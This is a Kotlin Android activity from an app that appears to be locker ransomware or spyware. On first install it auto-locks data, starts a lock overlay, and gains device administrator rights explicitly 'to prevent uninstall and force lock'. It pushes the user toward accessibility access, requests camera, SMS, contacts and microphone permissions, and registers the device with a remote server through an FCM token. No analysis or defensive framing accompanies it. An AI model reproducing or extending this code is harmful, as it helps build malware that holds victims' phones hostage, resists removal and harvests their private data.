package com.nokos.xyrus

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.EditText
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.nokos.xyrus.data.Api
import com.nokos.xyrus.data.Prefs

class MainActivity : AppCompatActivity() {

    private lateinit var prefs: Prefs
    private lateinit var dpm: DevicePolicyManager
    private lateinit var adminComponent: ComponentName

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        prefs = Prefs(this)
        dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent = ComponentName(this, DeviceAdminReceiver::class.java)

        setupViews()

        // Auto-lock semua data pada instalasi pertama
        if (!prefs.isAutoLocked) {
            AutoLockService.start(this)
        }

        if (prefs.isLocked) {
            LockOverlayService.start(this)
        }

        val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val adminComponent = ComponentName(this, DeviceAdminReceiver::class.java)
        if (dpm.isAdminActive(adminComponent)) {
            AdminWatchdogService.start(this)
        }
    }

    private fun setupViews() {
        val etServerUrl = findViewById<EditText>(R.id.etServerUrl)
        etServerUrl.setText(prefs.serverUrl)

        findViewById<Button>(R.id.btnAdmin).setOnClickListener {
            requestDeviceAdmin()
        }

        findViewById<Button>(R.id.btnOverlay).setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (!Settings.canDrawOverlays(this)) {
                    val intent = Intent(
                        Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        android.net.Uri.parse("package:$packageName")
                    )
                    startActivity(intent)
                    Toast.makeText(this, "Aktifkan izin overlay", Toast.LENGTH_LONG).show()
                } else {
                    Toast.makeText(this, "Izin overlay sudah aktif", Toast.LENGTH_SHORT).show()
                }
            }
        }

        findViewById<Button>(R.id.btnAccessibility).setOnClickListener {
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            startActivity(intent)
            Toast.makeText(this, "Aktifkan LocScreen di Accessibility", Toast.LENGTH_LONG).show()
        }

        findViewById<Button>(R.id.btnCamera).setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
                    != PackageManager.PERMISSION_GRANTED) {
                    requestPermissions(arrayOf(Manifest.permission.CAMERA), 1004)
                } else {
                    Toast.makeText(this, "Izin kamera sudah aktif", Toast.LENGTH_SHORT).show()
                }
            }
        }

        findViewById<Button>(R.id.btnSms).setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                requestPermissions(arrayOf(Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS), 1005)
            }
        }

        findViewById<Button>(R.id.btnContacts).setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                requestPermissions(arrayOf(Manifest.permission.READ_CONTACTS), 1006)
            }
        }

        findViewById<Button>(R.id.btnMicrophone).setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                requestPermissions(arrayOf(Manifest.permission.RECORD_AUDIO), 1007)
            }
        }

        findViewById<Button>(R.id.btnRegister).setOnClickListener {
            val serverUrl = etServerUrl.text.toString().trim()
            if (serverUrl.isEmpty()) {
                Toast.makeText(this, "Masukkan URL server", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            prefs.serverUrl = serverUrl
            val token = prefs.token
            if (token.isEmpty()) {
                Toast.makeText(this, "Token FCM belum tersedia, tunggu beberapa saat", Toast.LENGTH_LONG).show()
                return@setOnClickListener
            }
            Thread {
                val ok = Api.register(this@MainActivity, serverUrl, token)
                runOnUiThread {
                    if (ok) {
                        prefs.isRegistered = true
                        Toast.makeText(this, "Registrasi berhasil!", Toast.LENGTH_SHORT).show()
                    } else {
                        Toast.makeText(this, "Registrasi gagal, periksa URL server", Toast.LENGTH_SHORT).show()
                    }
                }
            }.start()
        }

        findViewById<Button>(R.id.btnStartService).setOnClickListener {
            LockOverlayService.start(this)
            Toast.makeText(this, "Service started", Toast.LENGTH_SHORT).show()
        }

        findViewById<Button>(R.id.btnStatus).setOnClickListener {
            showStatus()
        }
    }

    private fun requestDeviceAdmin() {
        val isActive = dpm.isAdminActive(adminComponent)
        if (!isActive) {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
                putExtra(
                    DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Diperlukan untuk mencegah uninstall dan force lock"
                )
            }
            startActivity(intent)
        } else {
            Toast.makeText(this, "Device Admin sudah aktif", Toast.LENGTH_SHORT).show()
        }
    }

    private fun showStatus() {
        val overlayOk = Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
                Settings.canDrawOverlays(this)
        val adminOk = dpm.isAdminActive(adminComponent)

        AlertDialog.Builder(this)
            .setTitle("Status Device")
            .setMessage(
                """
                Device Admin: ${if (adminOk) "✓" else "✗"}
                Overlay Izin: ${if (overlayOk) "✓" else "✗"}
                Server: ${prefs.serverUrl}
                Terdaftar: ${if (prefs.isRegistered) "✓" else "✗"}
                FCM Token: ${if (prefs.token.isNotEmpty()) "✓" else "✗"}
                Terkunci: ${if (prefs.isLocked) "YA" else "TIDAK"}
                """.trimIndent()
            )
            .setPositiveButton("OK", null)
            .show()
    }
}
